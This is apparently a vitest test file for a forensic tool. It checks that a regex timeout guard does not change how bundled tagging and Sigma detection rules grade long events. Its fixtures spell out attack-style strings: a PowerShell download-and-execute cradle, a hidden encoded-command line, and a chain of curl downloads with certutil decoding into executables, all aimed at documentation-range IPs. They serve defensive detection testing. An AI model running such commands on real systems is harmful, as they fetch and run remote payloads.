// #3903 follow-up: the regex time guard must never change how the BUNDLED rules grade realistic
// long events. Every bundled tags.yaml rule and every bundled Sigma rule is run twice over long,
// realistic text (an encoded PowerShell ScriptBlock, an encoded command line, a cmd.exe/curl chain,
// a long web request): once through the guarded matcher the import pass uses, once through a copy
// of the same modules whose regexes run plain `RegExp.test` with no guard. The verdicts must be
// identical, and the guarded run must never time out.
//
// The guarded side uses the rules exactly as production compiles them (#3914): the tagger store's
// bundled-default ruleset and the bundled Sigma set's own compiled rules. Both run every regex on
// the shipped budget (GUARDED_SHIPPED_BUDGET_MS, ~70x the slowest shipped regex on these inputs),
// so the verdicts do not depend on how fast the CI runner is. The tight analyst budgets of #3903
// made a Windows runner time out win_ads_stream_exec on curlChain.
import { describe, expect, it, vi } from "vitest";
import { readFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import type { ForensicEvent } from "../../src/analysis/stateTypes.js";
import type { SigmaRule, SigmaSelection } from "../../src/analysis/sigmaRuleTypes.js";
import { GUARDED_SHIPPED_BUDGET_MS, type GuardedRegex } from "../../src/analysis/guardedRegex.js";

const TAGS_YAML = readFileSync(fileURLToPath(new URL("../../data/tags.yaml", import.meta.url)), "utf8");
const GUARD = "../../src/analysis/guardedRegex.js";

/** The same modules, with the guard replaced by a plain RegExp test (no strip, no timeout). */
async function loadUnguarded() {
  vi.resetModules();
  vi.doMock(GUARD, async (importOriginal) => {
    const orig = await importOriginal<typeof import("../../src/analysis/guardedRegex.js")>();
    const plain = (pattern: string, flags?: string): GuardedRegex => {
      const regex = new RegExp(pattern, flags);
      return {
        regex,
        budgetMs: Infinity,
        test: (value: string) => {
          regex.lastIndex = 0;
          return regex.test(value);
        },
      };
    };
    return { ...orig, createGuardedRegex: plain };
  });
  const taggerStore = await import("../../src/analysis/taggerStore.js");
  const taggerRules = await import("../../src/analysis/taggerRules.js");
  const sigmaMatch = await import("../../src/analysis/sigmaMatch.js");
  vi.doUnmock(GUARD);
  vi.resetModules();
  return { taggerStore, taggerRules, sigmaMatch };
}

async function loadGuarded() {
  vi.resetModules();
  const taggerStore = await import("../../src/analysis/taggerStore.js");
  const taggerRules = await import("../../src/analysis/taggerRules.js");
  const sigmaMatch = await import("../../src/analysis/sigmaMatch.js");
  const bundled = await import("../../src/analysis/sigmaBundledRules.js");
  return { taggerStore, taggerRules, sigmaMatch, bundled };
}

// ── Realistic long values (synthetic: documentation IP ranges, made-up hosts) ─────────────────
const SCRIPT = "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/stage2.ps1'); $c=1;";
const B64 = Buffer.from(SCRIPT.repeat(200), "utf16le").toString("base64");
const cap = (s: string, n = 16_384) => s.slice(0, n);

const SCRIPTBLOCK_4104 = cap(
  "Creating Scriptblock text (1 of 1):\r\n" +
    "function Invoke-Stage { param($u) $b = [Convert]::FromBase64String('" +
    B64 +
    "'); [Reflection.Assembly]::Load($b) }\r\nScriptBlock ID: 6a1d7c1e-0000-4000-8000-000000000001\r\nPath: ",
);
const SCRIPTBLOCK_8K = cap(SCRIPTBLOCK_4104, 8_192);
const ENCODED_CMD = cap(`powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand ${B64}`);
const CURL_CHAIN = cap(
  "cmd.exe /c " +
    Array.from(
      { length: 300 },
      (_, i) =>
        `curl -s -k -o C:\\Windows\\Temp\\p${i}.bin http://203.0.113.${i % 250}/d/${i}.bin && certutil -decode C:\\Windows\\Temp\\p${i}.bin C:\\Users\\Public\\p${i}.exe && `,
    ).join(""),
);
const HOSTAPP_4103 = cap(
  `HostApplication=powershell.exe -enc ${B64}\nCommandInvocation(Invoke-Expression): "${SCRIPT}"`,
);

const LONG_TEXTS: Record<string, string> = {
  scriptblock16k: SCRIPTBLOCK_4104,
  scriptblock8k: SCRIPTBLOCK_8K,
  encodedCmd: ENCODED_CMD,
  curlChain: CURL_CHAIN,
  hostApp: HOSTAPP_4103,
};

function event(id: string, text: string): ForensicEvent {
  return {
    id,
    timestamp: "2026-06-01T00:00:00Z",
    asset: "WS-LAB-01",
    description: `(EID 4104) - ${text}`,
    message: text,
    commandLine: text,
    processName: "powershell.exe",
    parentName: "cmd.exe",
    path: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    severity: "Info",
    mitreTechniques: [],
    relatedFindingIds: [],
    sourceScreenshots: [],
  };
}

// ── Sigma records: every field a rule reads holds the long text, alone and with its own value ──
function selectionFields(sel: SigmaSelection): { field: string; value: string }[] {
  const firstValue = (values: readonly unknown[]) => String(values[0] ?? "").replace(/[*?]/g, "");
  if (sel.kind === "map") return sel.fields.map((f) => ({ field: f.field, value: firstValue(f.values) }));
  if (sel.kind === "list")
    return sel.alternatives.flat().map((f) => ({ field: f.field, value: firstValue(f.values) }));
  return [{ field: "keyword", value: firstValue(sel.values) }];
}

function sigmaRecords(rule: SigmaRule, text: string): Record<string, unknown>[] {
  const fields = rule.detection.selections.flatMap(selectionFields);
  const plain: Record<string, unknown> = {};
  const seeded: Record<string, unknown> = {};
  for (const { field, value } of fields) {
    plain[field] = text;
    seeded[field] = `${text.slice(0, 12_000)} ${value} ${text.slice(0, 2_000)}`;
  }
  return [plain, seeded];
}

describe("regex guard never changes how bundled rules grade realistic long events (#3903)", () => {
  it("bundled tags.yaml: guarded verdict equals the unguarded matcher, with no timeout", async () => {
    const plain = await loadUnguarded();
    const guarded = await loadGuarded();
    const plainRules = plain.taggerStore.compileText(TAGS_YAML).rules;
    // As production loads the bundled default: no edited copy, no operator file, no pack.
    const saved = process.env.TAGGER_RULES_FILE;
    delete process.env.TAGGER_RULES_FILE;
    const noUserCopy = join(tmpdir(), `dfir-3914-no-user-copy-${process.pid}.yaml`);
    const loaded = await new guarded.taggerStore.TaggerStore(noUserCopy).load().finally(() => {
      if (saved !== undefined) process.env.TAGGER_RULES_FILE = saved;
    });
    expect(loaded.source).toBe("default");
    const guardedRules = loaded.rules;
    expect(guardedRules.map((r) => r.id)).toEqual(plainRules.map((r) => r.id));
    expect(guardedRules.length).toBeGreaterThan(50);
    const budgets = guardedRules.flatMap((r) =>
      [...r.all, ...r.any, ...r.none].flatMap((c) => (c.op.kind === "regex" ? [c.op.re.budgetMs] : [])),
    );
    expect(budgets.length).toBeGreaterThan(50);
    expect(new Set(budgets)).toEqual(new Set([GUARDED_SHIPPED_BUDGET_MS]));

    const mismatches: string[] = [];
    let fired = 0;
    for (const [name, text] of Object.entries(LONG_TEXTS)) {
      const ev = event(name, text);
      guardedRules.forEach((rule, i) => {
        const got = guarded.taggerRules.matchEventGuarded(ev, rule);
        const want = plain.taggerRules.matchEvent(ev, plainRules[i]);
        if (got === true) fired++;
        if (got !== want) mismatches.push(`${rule.id} on ${name}: guarded ${got}, plain ${want}`);
      });
    }
    expect(mismatches).toEqual([]);
    // The inputs are not inert: the encoded-PowerShell rules do fire on them.
    expect(fired).toBeGreaterThan(0);
  });

  it("bundled Sigma rules: guarded verdict equals the unguarded matcher, with no timeout", async () => {
    const plain = await loadUnguarded();
    const guarded = await loadGuarded();
    const { set, problem } = guarded.bundled.loadBundledSigmaRuleSet();
    expect(problem).toBeUndefined();
    const loaded = [...set.sources.values()].flatMap((s) => [
      ...s.always,
      ...[...s.index.values()].flatMap((m) => [...m.values()].flat()),
    ]);
    // The set's own compiled rules: what the import pass grades with.
    const compiled = [...new Map(loaded.map((r) => [r.ref.id, r.compiled])).values()];
    expect(compiled.length).toBeGreaterThan(50);
    const budgets = compiled.flatMap((c) => c.regexBudgetsMs);
    expect(budgets.length).toBeGreaterThan(50);
    expect(new Set(budgets)).toEqual(new Set([GUARDED_SHIPPED_BUDGET_MS]));

    const resolve = guarded.sigmaMatch.plainResolver;
    const mismatches: string[] = [];
    let fired = 0;
    for (const g of compiled) {
      const rule = g.rule;
      const p = plain.sigmaMatch.compileSigmaRule(rule);
      for (const [name, text] of Object.entries(LONG_TEXTS)) {
        for (const record of sigmaRecords(rule, text)) {
          const got = g.evaluate(record, resolve);
          const want = p.evaluate(record, plain.sigmaMatch.plainResolver);
          if (got === true) fired++;
          if (got !== want) mismatches.push(`${rule.title} on ${name}: guarded ${got}, plain ${want}`);
        }
      }
    }
    expect(mismatches).toEqual([]);
    // Some bundled rules do match the seeded records: the comparison is not all "no match".
    expect(fired).toBeGreaterThan(0);
  });
});
